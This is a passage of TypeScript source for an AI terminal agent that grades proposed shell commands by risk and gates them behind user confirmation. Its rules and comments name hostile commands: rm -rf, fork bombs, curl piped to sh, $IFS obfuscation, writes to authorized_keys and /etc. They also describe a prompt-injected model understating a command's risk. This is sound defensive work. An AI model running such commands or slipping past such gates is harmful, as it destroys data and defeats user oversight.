import { panelShellPath, winRMShellLabel } from './panelShell'
import { chat, AVAILABLE_TOOLS, ChatCancelledError, ChatTimeoutError, captureChatConfiguration } from './llm'
import { prepareAgentContext } from './contextCompaction'
import { executeCommand, startCommand, captureTerminal, collectOutput, sendTerminalKey, interruptJob } from './terminalAgent'
import type { ExecuteResult } from './terminalAgent'
import {
  commandEchoesObservedOutput,
  noteObservedOutput,
  resetObservedOutput,
} from './localRisk'
import { useAIStore } from '../stores/aiStore'
import { useSettingsStore } from '../stores/settingsStore'
import { useTabStore } from '../stores/tabStore'
import { usePanelStore } from '../stores/panelStore'
import { useSessionStore } from '../stores/sessionStore'
import { useSkillStore } from '../stores/skillStore'
import { loadRemoteMCPTools, toAgentToolEntry, callRemoteMCPTool, isRemoteMCPTool } from './mcpTools'
import { GetSkillFile, ListSkillFiles } from '../../bindings/github.com/ys-ll/uniterm/app'
import { maxTurnsReachedPlaceholder, type AIAttachment, type AIMessage } from '../types/ai'
import { Events } from '@wailsio/runtime'
import { watch } from 'vue'
import { normalizeAIRetryCount, normalizeAIRetryInterval } from '../types/settings'
import { CancelAIRequest } from '../../bindings/github.com/ys-ll/uniterm/app'
import {
  InputValidationError,
  validateRequiredString,
  validateObject,
} from '../utils/runtimeTypeCheck'

import type { AILockConflict } from '../stores/tabStore'

export interface RunAgentResult {
  blocked?: AILockConflict[]
}

// Resolve the terminal panel currently shown on the foreground tab. Session
// runs use their own bound panels instead; this is only the auto-bind source
// for a session that has no associated terminal yet.
function getActivePanel() {
  const tabStore = useTabStore()
  const panelStore = usePanelStore()

  const activeTab = tabStore.activeTab
  if (!activeTab) return undefined

  if (activeTab.type === 'terminal' || activeTab.type === 'settings') {
    return panelStore.getPanel(activeTab.panelId)
  }

  if (activeTab.type === 'workspace' && activeTab.activePanelId) {
    return panelStore.getPanel(activeTab.activePanelId)
  }

  return undefined
}

// Existing (still-open) panels associated with a session. Closed panels are
// ignored so stale panel ids never leak into prompts or locks.
function existingBoundPanelIds(sessionId: string | undefined): string[] {
  if (!sessionId) return []
  const store = useAIStore()
  const panelStore = usePanelStore()
  return store.getBoundPanelIds(sessionId).filter(id => !!panelStore.getPanel(id))
}

function getSessionActivePanel(sessionId: string | undefined) {
  if (sessionId) {
    const panelStore = usePanelStore()
    const ids = existingBoundPanelIds(sessionId)
    for (const id of ids) {
      const p = panelStore.getPanel(id)
      if (p?.sessionId) return p
    }
    if (ids.length > 0) return panelStore.getPanel(ids[0])
  }
  return getActivePanel()
}

function hasActiveSessionFor(sessionId: string | undefined): boolean {
  return !!getSessionActivePanel(sessionId)?.sessionId
}

// Report which panels of a session are currently occupied by another running
// session. Used by the UI before clearing the input so a blocked send keeps
// the draft intact, and by runAgent as the atomic pre-flight check.
export function checkRunLocks(sessionId?: string): AILockConflict[] {
  const store = useAIStore()
  const sid = sessionId ?? store.currentSessionId ?? undefined
  if (!sid) return []
  const tabStore = useTabStore()
  let bound = existingBoundPanelIds(sid)
  if (bound.length === 0) {
    const active = getActivePanel()
    if (active) bound = [active.id]
  }
  const conflicts: AILockConflict[] = []
  for (const panelId of bound) {
    const owner = tabStore.getAIPanelOwner(panelId)
    if (owner && owner !== sid) conflicts.push({ panelId, ownerSessionId: owner })
  }
  return conflicts
}

type RiskLevel = 'read' | 'write' | 'dangerous'

export const VALID_RISK: readonly RiskLevel[] = ['read', 'write', 'dangerous']

// ── 规则说明（前后端共用，必须与 backend/mcp/risk.go 以及
//    backend/mcp/risk_test.go / 本文件测试的注释保持逐条一致）──────────────────
//
// RISK RULES v2 — backend/mcp/risk.go == frontend/src/services/agent.ts
//
//  0. 空命令/缺失命令 → dangerous（默认关闭）。
//  1. 整行包含 ":|:" 或 "|:&"（小写）→ dangerous（fork bomb，先于分割判断）。
//  2. 整行按 `;`、换行、回车（CR）、`|`、`&` 分割为若干段；重定向内部的 `&`
//     不是分隔符（`2>&1`、`>&2`、`&>file` 不切割）。反斜杠转义下一个字节
//     （`\"`、`\'` 不开启/结束引号段），单引号内的反斜杠是字面量。
//     CR 也算分隔符：PTY 的 ICRNL 会把命令行里的 CR 变成第二个换行。
//  3. 每段（匹配时小写；head 逐 token 归一）：
//     a. 剥 wrapper（始终保留 ≥1 个 token，绝不越界）：环境变量赋值（token 含
//     `=`）、sudo/doas/nohup/time/nice/env/command/exec。wrapper 识别走
//     normalizeHead，所以 `/usr/bin/sudo`、`C:\x\sudo.exe` 同样被识别。每个
//     wrapper 用自己的选项表解析前导选项（带单独参数的选项连同参数一起跳过；
//     `--` 终止选项）。**表中没有的 wrapper 选项 → dangerous（F-02：未知选项
//     可能携带 payload，如 nice/time/env 的隐藏参数）**；
//     `env -S/--split-string` → dangerous（直接执行任意命令串）。
//     仅剩一个赋值 token 时判 read（不执行任何命令）。
//     b. head 归一：去引号、去前导 `\`、`\`→`/`、取 path.Base、小写、去 `.exe`
//     （覆盖 `/bin/rm -rf /`、`\rm -rf`、`command rm -rf`、C:\...\rm.exe）。
//     c. 嵌套 shell 代码分两档（F-02）：
//     - 隐藏执行体 —— 解释器 `-c/-e/--eval`（sh/bash/zsh/dash/ash/ksh/csh/
//     tsh/fish/cmd/powershell/pwsh/python/node/perl/ruby）、`eval …`、
//     `xargs …` —— payload 无法静态判断，**一律 dangerous**；
//     - `$( … )`、`<( … )`、`>( … )`、反引号、`find -exec/-execdir <cmd>` ——
//     递归按本规则分类，结果至少 write；内层 dangerous 直接判 dangerous。
//     嵌套判定**先于**赋值段判定：`A=$(rm -rf ~)` 必须先看到 `$( … )` 里的
//     命令，不能因为 head 长得像赋值就判 read。
//     d. dangerous：`rm` 带递归+强制（-rf/-fr 或 -r 与 -f 分写）、mkfs*、
//     `dd of=/dev/*`、shutdown/reboot/halt/poweroff/init/fdisk/parted/wipefs/
//     shred、`find -delete`、重定向目标位于 /etc /boot /sys /dev /proc/sys
//     之下（/dev/null 豁免）、cp/mv/tee/install/rsync/dd/truncate 的文件
//     参数位于上述危险路径。
//     e. 每个重定向目标单独判定：`/dev/null` 忽略，其余目标至少 write
//     （`echo k >> ~/.ssh/authorized_keys 2>/dev/null` 必须非 read）。
//     f. 只读放行：head 在 READ_HEADS 中，或 head 在 READ_SUBS 中且第二个
//     token 是列出的只读子命令（git status、kubectl get、systemctl
//     status…），且没有其它 write 信号 → read；只读命令带写选项/写参数
//     （F-02：sort -o/--output、date -s/--set、find -fprint/-fprint0/-fprintf/
//     -fls/-ok/-okdir、git --output、hostname 带参数）→ 至少 write；
//     带短选项写选项时**粘连写法也算**（`sort -oFILE`、`date -s20200101`）；
//     交互式分页器（less/more/man/top）已移出只读表（可执行子命令）；
//     **其它任何命令默认至少 write**。
//  4. 整行 `curl|wget|fetch … | sh|bash|zsh|sudo sh|sudo bash` → dangerous
//     （classifyDownloadPipe，由调用方叠加）。
//
// The model is untrusted: its self-reported `risk` may only RAISE the local
// grade, never lower it (see getRisk).

const RISK_ORDER: Record<RiskLevel, number> = { read: 0, write: 1, dangerous: 2 }

/** classifyCommand grades a shell command line (RISK RULES v2). */
export function classifyCommand(cmd: string): RiskLevel {
  if (!cmd.trim()) return 'dangerous' // default closed
  cmd = normalizeObfuscation(cmd)
  const low = cmd.toLowerCase()
  if (low.includes(':|:') || low.includes('|:&')) return 'dangerous'
  let overall: RiskLevel = 'read'
  for (const seg of splitSegments(cmd)) {
    const r = classifySegment(seg)
    if (r === 'dangerous') return 'dangerous'
    if (r === 'write') overall = 'write'
  }
  return overall
}

/**
 * Fold the shell word-splitting trick into plain spaces: bash expands $IFS and
 * ${IFS} to " \t\n", so "rm${IFS}-rf${IFS}~" really runs "rm -rf ~" and
 * "cat${IFS}/etc/passwd" runs "cat /etc/passwd". Mirror of
 * normalizeObfuscation in backend/ai/mcp/risk.go.
 */
function normalizeObfuscation(cmd: string): string {
  if (!/\$\{?ifs\}?/i.test(cmd)) return cmd
  return cmd.replace(/\$\{ifs\}|\$ifs/gi, ' ')
}

/**
 * Split on ;, newline, carriage return, | and & — but not on '&' inside a
 * redirection. A backslash escapes the next byte, so `\"` / `\'` never open or
 * close a quoted span (inside single quotes a backslash is literal). CR is a
 * separator because a PTY with ICRNL turns it into a second command line.
 * Mirror of splitSegments in backend/ai/mcp/risk.go.
 */
function splitSegments(cmd: string): string[] {
  const segs: string[] = []
  let start = 0
  let quote = ''
  for (let i = 0; i < cmd.length; i++) {
    const c = cmd[i]
    if (c === '\\' && quote !== "'") {
      i++ // escaped byte: it carries no syntax meaning
      continue
    }
    if (quote) {
      if (c === quote) quote = ''
      continue
    }
    if (c === "'" || c === '"') {
      quote = c
      continue
    }
    if (c === ';' || c === '\n' || c === '\r' || c === '|') {
      segs.push(cmd.slice(start, i))
      start = i + 1
      continue
    }
    if (c === '&') {
      const prev = i > 0 ? cmd[i - 1] : ''
      const next = i + 1 < cmd.length ? cmd[i + 1] : ''
      if (prev === '>' || next === '>') continue // fd dup or "&>"
      segs.push(cmd.slice(start, i))
      start = i + 1
    }
  }
  segs.push(cmd.slice(start))
  return segs
}

const WRAPPERS: Record<string, true> = {
  sudo: true, doas: true, nohup: true, time: true, nice: true, env: true,
  command: true, exec: true,
}

// F-02: each wrapper's option vocabulary — `flags` take no argument,
// `argOpts` consume the following word. Anything outside the table is
// unknown → dangerous (default closed). Keys are lowercase because matching
// runs on normalizeHead/toLowerCase output ("-C"/"-c" and "-U"/"-u"
// collapse — both spellings take an argument either way). Keep in sync with
// wrapperSpecs in backend/mcp/risk.go.
interface WrapperSpec { flags: string[]; argOpts: string[] }

const WRAPPER_SPECS: Record<string, WrapperSpec> = {
  sudo: {
    flags: [
      '-a', '-b', '-e', '-h', '-i', '-k', '-l', '-n', '-s', '-v',
      '--askpass', '--background', '--edit', '--help', '--list',
      '--login', '--non-interactive', '--preserve-env', '--reset-timestamp',
      '--shell', '--stdin', '--validate', '--version',
    ],
    argOpts: [
      '-c', '-d', '-g', '-p', '-r', '-t', '-T', '-u',
      '--chdir', '--close-from', '--command-timeout', '--group',
      '--host', '--other-user', '--prompt', '--role', '--type', '--user',
    ],
  },
  doas: {
    flags: ['-a', '-b', '-s', '--help', '--version'],
    argOpts: [
      '-c', '-d', '-g', '-p', '-r', '-t', '-u',
      '--group', '--prompt', '--role', '--type', '--user',
    ],
  },
  nohup: { flags: ['--help', '--version'], argOpts: [] },
  time: {
    flags: ['-a', '-p', '-v', '--append', '--portability', '--verbose', '--help', '--version'],
    argOpts: ['-f', '-o', '--format', '--output'],
  },
  nice: {
    flags: ['--help', '--version'],
    argOpts: ['-n', '--adjustment'],
  },
  env: {
    flags: ['-i', '--debug', '--help', '--ignore-environment', '--version'],
    argOpts: ['-c', '-p', '-s', '--chdir', '--path', '--split-string', '--unset', '-u'],
  },
  command: { flags: ['-p', '-v'], argOpts: [] },
  exec: { flags: ['-c', '-i', '-l'], argOpts: ['-a'] },
}

/** Interpreters that execute a code string passed through an option. */
const EVAL_FLAG_HEADS: Record<string, string[]> = {
  sh: ['-c'], bash: ['-c'], zsh: ['-c'], dash: ['-c'], ash: ['-c'],
  ksh: ['-c'], csh: ['-c'], tcsh: ['-c'], fish: ['-c'],
  cmd: ['/c', '-c'], powershell: ['-c', '-command'], pwsh: ['-c', '-command'],
  python: ['-c'], python3: ['-c'], node: ['-e', '--eval'],
  perl: ['-e'], ruby: ['-e'],
}

const DANGER_HEADS: Record<string, true> = {
  mkfs: true, shutdown: true, reboot: true, halt: true, poweroff: true,
  init: true, fdisk: true, parted: true, wipefs: true, shred: true,
}

const DANGEROUS_PATHS = ['/etc/', '/boot/', '/sys/', '/dev/', '/proc/sys/']

const REDIRECT_SEP: Record<string, true> = {
  ' ': true, '\t': true, '\n': true, ';': true, '|': true, '&': true,
  '<': true, '>': true, '(': true, ')': true,
}

/** A token carrying an env assignment ("FOO=1"), not a redirection. */
function isAssignmentToken(word: string): boolean {
  return word.includes('=') && !word.includes('<') && !word.includes('>')
}

/**
 * Strip env assignments and privileged/nohup wrappers so "sudo -u root rm" is
 * judged as "rm". Wrapper detection goes through normalizeHead, so
 * "/usr/bin/sudo" and "C:\\x\\sudo.exe" are recognised too. Each wrapper
 * consumes its own leading options via its option table. Always keeps at
 * least one token: a bare wrapper word can never run past the end of the
 * list.
 *
 * F-02: an option the wrapper's table does not know grades 'dangerous' —
 * unknown wrapper options may carry a payload ("nice -n 5 rm -rf …" and
 * "env -S 'rm -rf …'" previously fell through to 'write' and skipped the
 * confirmation dialog). env -S/--split-string always grades dangerous.
 */
function stripWrappers(words: string[]): { head: string; rest: string[]; risk: RiskLevel } {
  let risk: RiskLevel = 'read'
  let rest = words.slice()
  while (rest.length > 1 && (WRAPPERS[normalizeHead(rest[0])] || isAssignmentToken(rest[0]))) {
    const w = normalizeHead(rest[0])
    rest = rest.slice(1)
    if (WRAPPERS[w]) {
      const r = stripWrapperOptions(w, rest)
      if (RISK_ORDER[r.risk] > RISK_ORDER[risk]) risk = r.risk
      rest = r.rest
    }
  }
  if (rest.length === 0) return { head: '', rest, risk }
  return { head: rest[0], rest, risk }
}

/**
 * Consume a wrapper's leading options using its table. "--" ends option
 * parsing (the next token is the command) and assignment tokens are skipped.
 * An option the table does not know, or env's -S/--split-string, grades
 * 'dangerous' (F-02: default closed).
 */
function stripWrapperOptions(wrapper: string, words: string[]): { risk: RiskLevel; rest: string[] } {
  const spec = WRAPPER_SPECS[wrapper]
  if (!spec) {
    // WRAPPERS only admits wrappers listed in WRAPPER_SPECS; treat a table
    // gap as unknown instead of silently passing options through.
    return { risk: 'dangerous', rest: words }
  }
  const flags = new Set(spec.flags)
  const argOpts = new Set(spec.argOpts)
  let out = words.slice()
  while (out.length > 1 && (out[0].startsWith('-') || isAssignmentToken(out[0]))) {
    const w = out[0].toLowerCase()
    out = out.slice(1)
    if (isAssignmentToken(w)) continue
    if (w === '--') break // end of options: the remaining words are the command
    let name = w
    const eq = w.indexOf('=')
    if (eq >= 0) name = w.slice(0, eq)
    if (wrapper === 'env' && (name === '-s' || name === '--split-string')) {
      // "env -S 'cmd'" executes its argument as a command line.
      return { risk: 'dangerous', rest: out }
    }
    if (!flags.has(name) && !argOpts.has(name)) return { risk: 'dangerous', rest: out }
    if (!w.includes('=') && argOpts.has(name) && out.length > 1) out = out.slice(1)
  }
  return { risk: 'read', rest: out }
}

/** Quotes dropped, '\' folded to '/', basename, lowercase, ".exe" stripped. */
function normalizeHead(head: string): string {
  let h = head.trim().replace(/^['"]+|['"]+$/g, '')
  h = h.replace(/^\\+/, '').replace(/\\/g, '/')
  const i = h.lastIndexOf('/')
  if (i >= 0) h = h.slice(i + 1)
  h = h.toLowerCase()
  return h.endsWith('.exe') ? h.slice(0, -4) : h
}

/**
 * Command substitutions: bodies of $( … ), <( … ), >( … ) and ` … ` spans.
 * Process substitution hides a command exactly like command substitution does,
 * so it is judged the same way. Mirror of substitutions in
 * backend/ai/mcp/risk.go.
 */
function substitutions(seg: string): string[] {
  const out: string[] = []
  for (let i = 0; i < seg.length; i++) {
    const c = seg[i]
    if (i + 1 < seg.length && (c === '$' || c === '<' || c === '>') && seg[i + 1] === '(') {
      let depth = 1
      let j = i + 2
      while (j < seg.length && depth > 0) {
        if (seg[j] === '(') depth++
        else if (seg[j] === ')') depth--
        j++
      }
      out.push(seg.slice(i + 2, j))
      i = j - 1
      continue
    }
    if (c === '`') {
      const end = seg.indexOf('`', i + 1)
      if (end >= 0) {
        out.push(seg.slice(i + 1, end))
        i = end
      } else {
        out.push(seg.slice(i + 1))
        i = seg.length
      }
    }
  }
  return out
}

/**
 * Recursively judged embedded shell code: substitutions, backticks and
 * find -exec bodies. These grade at least write (they hide the inner command
 * from the head-based rules). Hard execution bodies — interpreter -c/-e,
 * eval, xargs — are handled by hardNestedSnippets and grade dangerous.
 */
function nestedSnippets(seg: string, head: string, words: string[]): string[] {
  const out: string[] = substitutions(seg)
  if (head === 'find') {
    for (let i = 0; i < words.length; i++) {
      if ((words[i] === '-exec' || words[i] === '-execdir') && i + 1 < words.length) {
        out.push(words.slice(i + 1).join(' '))
        break
      }
    }
  }
  return out
}

/**
 * Hidden *execution bodies* whose payload cannot be judged statically:
 * interpreter -c/-e/--eval strings, eval arguments and xargs command tails
 * (F-02). Any hit grades dangerous — mirror of hardNestedSnippets in
 * backend/mcp/risk.go.
 */
function hardNestedSnippets(head: string, words: string[]): string[] {
  const out: string[] = []
  const flags = EVAL_FLAG_HEADS[head]
  if (flags) {
    for (let i = 1; i < words.length; i++) {
      if (flags.includes(words[i].toLowerCase()) && i + 1 < words.length) {
        out.push(words.slice(i + 1).join(' '))
        break
      }
    }
  }
  if (head === 'eval' && words.length > 1) out.push(words.slice(1).join(' '))
  if (head === 'xargs' && words.length > 1) out.push(words.slice(1).join(' '))
  return out
}

/** File targets of the segment's redirections (fd dups / quotes excluded). */
function redirectTargets(seg: string): string[] {
  const targets: string[] = []
  for (let i = 0; i < seg.length; i++) {
    const c = seg[i]
    if (c === "'" || c === '"') {
      i++
      while (i < seg.length && seg[i] !== c) i++
      continue
    }
    if (c !== '>') continue
    let j = i + 1
    while (j < seg.length && seg[j] === '>') j++
    if (seg[j] === '|') j++ // ">|" noclobber
    while (j < seg.length && (seg[j] === ' ' || seg[j] === '\t')) j++
    if (seg[j] === '&') { // "2>&1" / ">&2"
      j++
      while (j < seg.length && seg[j] >= '0' && seg[j] <= '9') j++
      i = j - 1
      continue
    }
    const start = j
    while (j < seg.length && !REDIRECT_SEP[seg[j]]) j++
    if (start < j) {
      targets.push(seg.slice(start, j).toLowerCase().replace(/^['"]+|['"]+$/g, ''))
    }
    i = j - 1
  }
  return targets
}

const READ_HEADS: Record<string, true> = {
  // POSIX / Unix-like inspection.
  // F-02: interactive pagers (less/more/man/top) were removed — they accept
  // shell escapes ("!sh") / spawn child processes. jq stays: every jq option
  // only reads files, none writes or execs. Mirror of readOnlyHeads in
  // backend/mcp/risk.go.
  ag: true, ack: true, basename: true, cat: true, cd: true, cmp: true,
  column: true, cut: true, date: true, df: true, diff: true, dirname: true,
  dig: true, du: true, echo: true, egrep: true, env: true, false: true,
  file: true, find: true, fgrep: true, free: true, grep: true, groups: true,
  head: true, hexdump: true, history: true, host: true, hostname: true,
  id: true, journalctl: true, jq: true, jobs: true, ls: true,
  lscpu: true, lsof: true, lsblk: true, md5sum: true,
  netstat: true, nproc: true, nslookup: true, od: true, ping: true,
  printenv: true, printf: true, ps: true, pwd: true, readlink: true,
  realpath: true, rg: true, seq: true, sha1sum: true, sha256sum: true,
  shasum: true, sleep: true, sort: true, ss: true, stat: true, strings: true,
  tail: true, test: true, traceroute: true, tr: true, tree: true,
  true: true, tty: true, type: true, uname: true, uniq: true, uptime: true,
  wc: true, which: true, who: true, whereis: true, whoami: true, xxd: true,
  // Windows / PowerShell inspection
  dir: true, 'format-list': true, 'format-table': true,
  'get-childitem': true, 'get-command': true, 'get-computerinfo': true,
  'get-content': true, 'get-date': true, 'get-item': true, 'get-process': true,
  'get-service': true, ipconfig: true, 'measure-object': true,
  'out-string': true, 'select-string': true, systeminfo: true, tasklist: true,
  'test-path': true, ver: true, 'where-object': true,
}

/** Read-only subcommands of multi-action tools (everything else ≥ write). */
const READ_SUBS: Record<string, string[]> = {
  git: ['status', 'log', 'diff', 'show', 'blame', 'grep', 'rev-parse', 'describe', 'ls-files', 'shortlog', 'reflog', 'version', 'help'],
  kubectl: ['get', 'describe', 'logs', 'top', 'version', 'explain', 'api-resources', 'api-versions', 'cluster-info'],
  docker: ['ps', 'images', 'logs', 'inspect', 'version', 'info', 'stats', 'top', 'port', 'history', 'diff', 'events', 'df', 'search'],
  podman: ['ps', 'images', 'logs', 'inspect', 'version', 'info', 'stats', 'top', 'port', 'history', 'diff', 'events', 'df', 'search'],
  systemctl: ['status', 'is-active', 'is-enabled', 'is-failed', 'list-units', 'list-unit-files', 'list-timers', 'list-sockets', 'show', 'cat', 'get', 'help'],
  service: ['status'],
  apt: ['list', 'search', 'show', 'policy', 'check', 'depends'],
  'apt-get': ['list', 'search', 'show', 'policy', 'check', 'depends'],
  dnf: ['list', 'info', 'search', 'provides', 'repolist', 'check-update'],
  yum: ['list', 'info', 'search', 'provides', 'repolist', 'check-update'],
  pip: ['list', 'show', 'freeze', 'check', 'debug'],
  pip3: ['list', 'show', 'freeze', 'check', 'debug'],
  npm: ['ls', 'list', 'view', 'info', 'outdated', 'search', 'why', 'ping', 'audit', 'root', 'prefix'],
  yarn: ['ls', 'list', 'view', 'info', 'outdated', 'search', 'why', 'ping', 'audit'],
  pnpm: ['ls', 'list', 'view', 'info', 'outdated', 'search', 'why', 'ping', 'audit'],
  brew: ['list', 'search', 'info', 'outdated', 'deps', 'config', 'doctor'],
  cargo: ['search', 'info', 'tree', 'metadata', 'verify-project'],
  gem: ['list', 'query', 'search', 'info', 'dependency'],
  go: ['version', 'env', 'list', 'doc', 'help'],
}

function classifySegment(seg: string): RiskLevel {
  const s = seg.trim()
  if (!s) return 'read'
  const words = s.split(/\s+/)
  const { head: rawHead, rest, risk: wrapRisk } = stripWrappers(words)
  if (wrapRisk === 'dangerous') {
    // F-02: an unknown wrapper option or env -S hides the executed payload —
    // default closed.
    return 'dangerous'
  }
  if (rest.length === 0) return 'read'
  const head = normalizeHead(rawHead)
  const joined = s.toLowerCase()
  if (joined.includes(':|:') || joined.includes('|:&')) return 'dangerous'

  // F-02: hidden execution bodies (interpreter -c/-e, eval, xargs) grade
  // dangerous outright — their payload cannot be judged statically.
  if (hardNestedSnippets(head, words).length > 0) return 'dangerous'

  // Nested shell code grades at least write; a dangerous inner grade wins.
  let risk: RiskLevel = 'read'
  for (const inner of nestedSnippets(s, head, words)) {
    if (!inner.trim()) { risk = 'write'; continue }
    if (classifyCommand(inner) === 'dangerous') return 'dangerous'
    risk = 'write' // floor: a nested snippet is at least a write (Go classifyNested)
  }

  // rm -rf / mkfs* / dd of=/dev/* / system-kill heads / find -delete
  const rmWords = words.map(w => w.toLowerCase())
  if (head === 'rm') {
    const hasRf = rmWords.some(w => w.includes('-rf') || w.includes('-fr'))
    const hasF = rmWords.some(w => w === '-f' || w.includes('-f'))
    if (hasRf || (rmWords.includes('-r') && hasF) || joined.includes('rm -rf')) return 'dangerous'
  }
  if (head.startsWith('mkfs') || (head === 'dd' && joined.includes('of=/dev/')) || DANGER_HEADS[head]) {
    return 'dangerous'
  }
  if (head === 'find' && rmWords.includes('-delete')) return 'dangerous'

  for (const target of redirectTargets(s)) {
    if (target === '/dev/null') continue
    const t = target.toLowerCase().replace(/^['"]+|['"]+$/g, '')
    if (DANGEROUS_PATHS.some(d => t.startsWith(d) || t === d.slice(0, -1))) return 'dangerous'
    risk = 'write'
  }

  if (['cp', 'mv', 'tee', 'install', 'rsync', 'dd', 'truncate'].includes(head)) {
    for (const w of rest.slice(1)) {
      const path = w.toLowerCase().replace(/^['"]+|['"]+$/g, '')
      if (DANGEROUS_PATHS.some(d => path.startsWith(d) || path === d.slice(0, -1))) return 'dangerous'
    }
  }

  // A segment whose only token is an assignment ("FOO=1") runs no command —
  // but only after the nested-body/redirect/danger checks above: an
  // assignment-looking head still executes its `$( … )` / `` ` … ` `` /
  // `<( … )` body (X-1a2393a77a).
  if (risk === 'read' && rest.length === 1 && isAssignmentToken(rawHead)) return 'read'

  // Default closed: only the read allowlist (heads and known read-only
  // subcommands) may grade read; every other command is at least a write.
  if (risk === 'read') {
    if (!isReadOnly(head, words)) risk = 'write'
    else if (hasUnsafeReadOption(head, rest)) {
      // F-02: a "read" command carrying a write option (sort -o,
      // git log --output, find -fprint, date -s …) must not grade read.
      risk = 'write'
    } else if (head === 'hostname' && hasPositionalArg(rest)) {
      // F-02: "hostname <name>" sets the hostname.
      risk = 'write'
    }
  }
  return risk
}

/** Read allowlist lookup: pure read heads, or listed read-only subcommands. */
function isReadOnly(head: string, words: string[]): boolean {
  if (READ_HEADS[head]) return true
  const subs = READ_SUBS[head]
  if (subs === undefined || words.length < 2) return false
  return subs.includes(words[1].toLowerCase())
}

// F-02: options that turn an otherwise read-only head into at least a write:
// the command still looks like an inspection tool but now writes a file or
// mutates state (appendix A of the audit doc). Matching is on the lowercased
// option name up to "=", plus the attached short-option form
// ("sort -oFILE" == "sort -o FILE"). Mirror of readUnsafeOptions in
// backend/ai/mcp/risk.go.
const READ_UNSAFE_OPTIONS: Record<string, string[]> = {
  sort: ['-o', '--output', '--compress-program'],
  date: ['-s', '--set'],
  find: ['-fprint', '-fprint0', '-fprintf', '-fls', '-ok', '-okdir'],
  git: ['--output'],
  rg: ['--pre', '--pre-glob'],
  history: ['-w', '-a', '-r', '-c', '-d'],
  go: ['-w'],
  npm: ['--fix', '--force'],
  yarn: ['--fix', '--force'],
  pnpm: ['--fix', '--force'],
}

function hasUnsafeReadOption(head: string, words: string[]): boolean {
  const opts = READ_UNSAFE_OPTIONS[head]
  if (!opts) return false
  for (let i = 1; i < words.length; i++) {
    const w = words[i]
    if (!w.startsWith('-')) continue
    const lw = w.toLowerCase()
    const eq = lw.indexOf('=')
    const name = eq >= 0 ? lw.slice(0, eq) : lw
    if (opts.includes(name)) return true
    // Attached short option: "sort -oFILE", "date -s20200101".
    for (const opt of opts) {
      if (opt.length === 2 && name.startsWith(opt) && name.length > opt.length) return true
    }
  }
  return false
}

/** Non-option operand after head — e.g. "hostname myhost" sets the name. */
function hasPositionalArg(words: string[]): boolean {
  for (let i = 1; i < words.length; i++) {
    if (!words[i].startsWith('-')) return true
  }
  return false
}

/** "curl … | sh" upgrades the whole line to dangerous. */
function classifyDownloadPipe(cmd: string): boolean {
  const low = cmd.toLowerCase()
  if (!low.includes('|')) return false
  for (const left of ['curl', 'wget', 'fetch']) {
    if (!low.includes(left)) continue
    for (const right of ['| sh', '|sh', '| bash', '|bash', '| zsh', '|zsh', '| sudo sh', '| sudo bash']) {
      if (low.includes(right)) return true
    }
  }
  return false
}

/**
 * getRisk grades a tool call locally (RISK RULES v2, mirrored from
 * backend/mcp/risk.go). The model's self-reported `risk` may only raise the
 * level — an injected model labeling `rm -rf ~` as "read" no longer skips the
 * confirmation dialog.
 */
export function getRisk(tu: { name: string; input: Record<string, unknown> }): RiskLevel {
  if (tu.name !== 'execute_command' && tu.name !== 'start_command') return 'dangerous'
  const cmd = typeof tu.input.command === 'string' ? tu.input.command : ''
  const computed: RiskLevel = !cmd
    ? 'dangerous'
    : classifyDownloadPipe(cmd) ? 'dangerous' : classifyCommand(cmd)
  const claimed = tu.input.risk
  if (claimed === 'read' || claimed === 'write' || claimed === 'dangerous') {
    // The model may only RAISE the level, never lower it.
    return RISK_ORDER[claimed] > RISK_ORDER[computed] ? claimed : computed
  }
  return computed
}

/**
 * Display string for a pending external MCP call: qualified name + JSON
 * arguments, truncated for the confirm panel. The pendingCommand keeps the
 * complete args in `mcpTool.args` — only this preview is shortened.
 */
function formatRemoteMCPCommand(qualifiedName: string, args: Record<string, unknown>): string {
  let json: string
  try {
    json = JSON.stringify(args ?? {})
  } catch {
    json = '"<unserializable arguments>"'
  }
  const MAX_ARGS = 600
  if (json.length > MAX_ARGS) {
    json = `${json.slice(0, MAX_ARGS)}… (+${json.length - MAX_ARGS} chars)`
  }
  return `${qualifiedName} ${json}`
}

// `echoed` means the command was observed in untrusted tool output (terminal,
// skill file, MCP result). Such a command always requires the normal
// confirmation dialog in Confirm modes, regardless of its declared/local risk.
// This only ever adds confirmation: bypass stays bypass, confirm_all is
// already true, and getRisk() is untouched.
function shouldConfirm(risk: RiskLevel, echoed = false): boolean {
  const store = useAIStore()
  switch (store.mode) {
    case 'confirm_all': return true
    case 'confirm_write': return echoed || risk !== 'read'
    case 'confirm_dangerous': return echoed || risk === 'dangerous'
    case 'bypass': return false
    default: return echoed || risk !== 'read'
  }
}

// ---- Tool input validators (FE-P0-3) ----
// Hand-rolled shape checks for the 7 most-used tools. The LLM is untrusted;
// `tu.input.command as string` would yield "[object Object]" for `command: {}`.
// On any failure we throw InputValidationError so the dispatch site can
// surface the error back to the model and continue the agent loop.

function positiveMilliseconds(value: unknown, fallback: number): number {
  return typeof value === 'number' && Number.isFinite(value) && value > 0 ? value : fallback
}

// MAX_TAIL_LINES mirrors the backend's maxScreenTailLines: the model chooses this
// number and it becomes a Go slice capacity, so it is clamped on both sides
// (X-a610341e66).
const MAX_TAIL_LINES = 10000

function nonNegativeLines(value: unknown, fallback: number, name: string): number {
  if (value === undefined || value === null) return fallback
  if (typeof value !== 'number' || !Number.isSafeInteger(value) || value < 0) {
    throw new InputValidationError(`${name} must be a non-negative integer`)
  }
  return Math.min(value, MAX_TAIL_LINES)
}

interface ExecuteCommandInput {
  command: string
  timeout_ms: number
  head_lines: number
  tail_lines: number
  panel?: string
}

function validateExecuteCommandInput(raw: unknown): ExecuteCommandInput {
  const obj = validateObject(raw, 'execute_command input')
  return {
    command: validateRequiredString(obj.command, 'command'),
    timeout_ms: positiveMilliseconds(obj.timeout_ms, 60000),
    head_lines: nonNegativeLines(obj.head_lines, 50, 'head_lines'),
    tail_lines: nonNegativeLines(obj.tail_lines, 300, 'tail_lines'),
    panel: typeof obj.panel === 'string' ? obj.panel : undefined,
  }
}

interface StartCommandInput {
  command: string
  panel?: string
}

function validateStartCommandInput(raw: unknown): StartCommandInput {
  const obj = validateObject(raw, 'start_command input')
  return {
    command: validateRequiredString(obj.command, 'command'),
    panel: typeof obj.panel === 'string' ? obj.panel : undefined,
  }
}

interface SendTerminalKeyInput {
  input?: string
  control?: 'ctrl_c' | 'ctrl_d' | 'enter'
  send_enter: boolean
  panel?: string
}

function validateSendTerminalKeyInput(raw: unknown): SendTerminalKeyInput {
  const obj = validateObject(raw, 'send_terminal_key input')
  const control = obj.control
  let validatedControl: 'ctrl_c' | 'ctrl_d' | 'enter' | undefined
  if (control === undefined) {
